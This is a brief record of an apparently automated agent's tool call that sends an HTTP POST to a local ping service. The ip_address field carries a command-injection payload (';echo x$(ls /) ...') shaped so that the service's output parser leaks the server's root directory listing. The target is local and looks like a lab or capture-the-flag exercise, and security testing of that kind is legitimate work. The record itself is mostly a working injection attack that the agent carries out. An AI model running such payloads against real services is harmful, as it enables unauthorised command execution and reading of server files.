# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, root directory listing should appear in Packets Transmitted field as space-separated filenames","directly_call_identifier":"list_root_via_parser_trick","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"ip_address=;echo x$(ls /) packets transmitted, 1 received, 0% packet loss","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32830/ping"}}
```

